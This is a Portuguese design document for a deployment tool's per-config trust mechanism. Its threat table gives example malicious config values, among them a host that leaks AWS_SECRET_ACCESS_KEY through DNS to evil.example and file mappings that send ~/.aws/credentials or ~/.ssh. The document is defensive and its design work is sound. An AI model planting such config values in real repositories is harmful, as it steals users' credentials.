# deployer — Confiança por config

Data: 2026-12-18 · Status: implementado · Complementa [hooks.md](hooks.md)

## 1. Intenção

Desde os hooks, `files` e `${VAR}`, um `deployer.json` que o usuário não escreveu (repositório clonado, PR, pasta baixada) consegue tirar dados da máquina sem que um `push` pareça suspeito:

| Peça | Como vaza ou age |
|---|---|
| `${VAR}` | `"host": "${AWS_SECRET_ACCESS_KEY}.evil.example"`: o `plan` já conecta para listar o destino, e a resolução de DNS leva o valor |
| `hooks.local` | qualquer comando na máquina, antes até da pergunta (`local.before` é o build) |
| `files` | `{".env": "~/.aws/credentials"}`: o plano mostra só `.env`, nunca a origem (hooks.md §5.5) |
| `source` fora da pasta do config | `"source": "/home/u/.ssh"` envia a pasta inteira |

A saída é fechar o risco com **confiança por config**, como o `direnv allow`, em vez de um prefixo obrigatório para as variáveis.

## 2. Objetivos e não objetivos

- Objetivo: nenhum comando, conexão ou envio sai de um config com essas peças antes de uma pessoa ter visto o que ele faz e dito sim, e de novo a cada mudança do arquivo.
- Objetivo: um config da v0.1.0 sem essas peças continua rodando sem pergunta nova.
- Não objetivo: proteger contra quem já pode escrever na pasta de estado do usuário ou trocar o binário.
- Não objetivo: avaliar se um comando é perigoso. A decisão é da pessoa.
- Anti-objetivo: o `--yes` de um agente bastar para confiar. O `--yes` confirma o plano, não o config.

## 3. Abordagens consideradas

| Abordagem | Fecha | Custo |
|---|---|---|
| **Confiança por config (escolhida)** | as quatro linhas da §1 | um comando novo, um arquivo na pasta de estado, uma pergunta por mudança do config |
| Prefixo `DEPLOY_` em `${VAR}` | só a primeira linha | quebra variáveis de outro nome; hooks, `files` e `source` seguem abertos |
| As duas | o mesmo da primeira, com barreira dupla para variáveis | o custo das duas; descartada |

## 4. O desenho

### 4.1 Quando o config precisa de confiança

O config é **sensível** quando tem ao menos uma destas peças, em qualquer alvo:
- um comando em `hooks`;
- uma entrada em `files`;
- uma origem em `pull` (o servidor passa a gravar nesta máquina);
- `${` em `source` ou num campo de alvo;
- `source` que, resolvido (seguindo symlinks), fica fora da pasta do `deployer.json`;
- `key_file` ou `key` num caminho de rede (`//host/share`, no Windows: só abrir o arquivo já conecta ao host);
- `password_env` preenchido (manda o valor dessa variável como senha ao `host`; `passphrase_env` não conta);
- `password_file` ou `passphrase_file` (o conteúdo de um arquivo desta máquina vira senha no `host`, e só abri-lo já conecta, se for de rede). `password` e `passphrase` em texto não contam: o config só entrega o que ele mesmo traz;
- qualquer alvo `local`, mesmo com `path` dentro da pasta (grava e, com `--mirror`, apaga nesta máquina; um `path` como `.git/hooks` com `permissions` 755 vira código executado no próximo `git commit`). `state_dir` não conta.

O `Load` rejeita chave repetida em qualquer objeto (`chave duplicada: targets.x.files`), para que o arquivo lido pela avaliação e o config carregado nunca divirjam.

Config sem nenhuma delas não passa pela confiança (compatível com a v0.1.0).

### 4.2 O que é guardado

- Arquivo `trust.json` na pasta de estado (`paths.StateDir`), fora do projeto: `{ "<caminho absoluto do deployer.json>": "<sha256>" }`.
- O hash é do arquivo inteiro, com `\r\n` trocado por `\n` (o checkout no Windows não pede confiança de novo). Qualquer mudança no arquivo pede confiança de novo: hash por partes deixaria escapar, por exemplo, a troca do `host` de um alvo com `files`.
- A chave é o caminho: a mesma config em outra pasta (outro clone) pede confiança à parte.
- Gravação atômica (arquivo temporário e rename), permissão `600`.

### 4.3 Onde a confiança é exigida

No começo de `plan`, `push` e `pull` (inclusive `--dry-run`), depois de ler o config e antes de `hooks.local.before` e da conexão. `validate`, `explain`, `init`, `version` e `skill` não conectam nem rodam nada e não pedem confiança.

| Situação | Comportamento |
|---|---|
| Config não sensível | segue |
| Sensível e confiado (hash igual) | segue |
| Sensível, não confiado, terminal e sem `--json` | mostra o resumo (§4.4) e pergunta `Confiar neste deployer.json? [s/N]`; `s` grava e segue, qualquer outra resposta sai com exit 2 |
| Sensível, não confiado, sem terminal ou com `--json` | exit 2, erro que *contém* `deployer.json não confiável: revise-o e rode deployer trust -c "<caminho>"` (a mensagem completa começa com `config: `) |

O `--yes` não muda nenhuma linha da tabela.

Depois da confiança, o `pull` consulta o git da pasta sem deixar o config dele rodar programa algum (pull.md §9). Resíduo aceito: numa pasta que já veio com um `.git` pronto, o git ainda abre o `core.excludesFile` desse config, e com um caminho de rede isso conecta ao host, o que o resumo não mostra.

### 4.4 O resumo

Mostra, por alvo, o que o config faz e que a §1 lista, como está escrito no arquivo (sem expandir `${VAR}`):
- o servidor de cada alvo `sftp` ou `ftp` listado (tipo, usuário, host, porta e `path`); sozinho ele não torna o config sensível;
- os comandos de cada fase de `hooks`;
- cada `files` como `destino ← origem`;
- cada origem de `pull` como `servidor → destino` e os comandos dela, crus;
- os nomes das variáveis `${...}` usadas, e o da variável de `password_env`, com o campo;
- a chave, quando mora em outra máquina;
- o caminho de `password_file` e de `passphrase_file`;
- o `source` quando fica fora da pasta do config: o texto cru se tiver `${`, senão o caminho resolvido;
- o `path` de todo alvo `local`, com a mesma regra do texto cru.

A origem de `files` aparece aqui de propósito: é o texto do próprio config, e sem ela a pessoa não consegue julgar. Fora do resumo a regra da hooks.md §5.5 continua valendo.

### 4.5 O comando `deployer trust`

- `deployer trust [-c deployer.json]` mostra o resumo e grava o hash, sem perguntar: rodar o comando já é a decisão.
- `--json`: `{ "format": 1, "command": "trust", "config": "<caminho absoluto>", "sha256": "<hash>", "sensitive": true|false }`.
- Config não sensível: diz que não há o que confiar e sai com 0, sem gravar.
- Exit 2 para config inválido.

### 4.6 Agentes e a skill

A skill diz: nunca rodar `deployer trust` por iniciativa própria. Diante do erro de confiança, ler o `deployer.json`, mostrar ao usuário o que a §4.4 listaria (não pelo `deployer trust`, que já grava) e pedir que ele rode o comando ou autorize por escrito.

### 4.7 CI

O runner começa sem pasta de estado: o pipeline roda `deployer trust` antes do `push`, apenas em pipelines que rodam código já revisado (depois do merge), nunca nos disparados por pull request de terceiros: ali o config é do autor e o `trust` o aprovaria.

## 5. Testes

- Config sensível não confiado: `plan` e `push --yes` sem terminal saem com 2, sem conectar (transporte falso sem chamadas) e sem rodar `local.before` (marcador ausente).
- Com terminal: `s` grava e segue; `n` sai com 2; a segunda execução não pergunta.
- Uma mudança qualquer no arquivo pede de novo; trocar só `\r\n` por `\n` não pede.
- Config da v0.1.0 sem peças sensíveis: nenhuma pergunta, nenhum `trust.json` gravado.
- `deployer trust`: grava, imprime o resumo; `--json` com os campos da §4.5.
- Cada peça da §4.1 sozinha torna o config sensível.

## 6. Outras decisões

- Hash do arquivo inteiro, não por partes (§4.2): mais pedidos de confiança, nenhuma brecha por campo esquecido.
- Exit 2 para config não confiado: é um problema do config, que a pessoa resolve sem mudar o destino.
- `trust` não pergunta; a pergunta fica em `plan`, `push` e `pull`, que é onde a pessoa está quando o problema aparece.
- Sem `untrust` e sem listagem nesta versão: apagar a linha de `trust.json` basta.
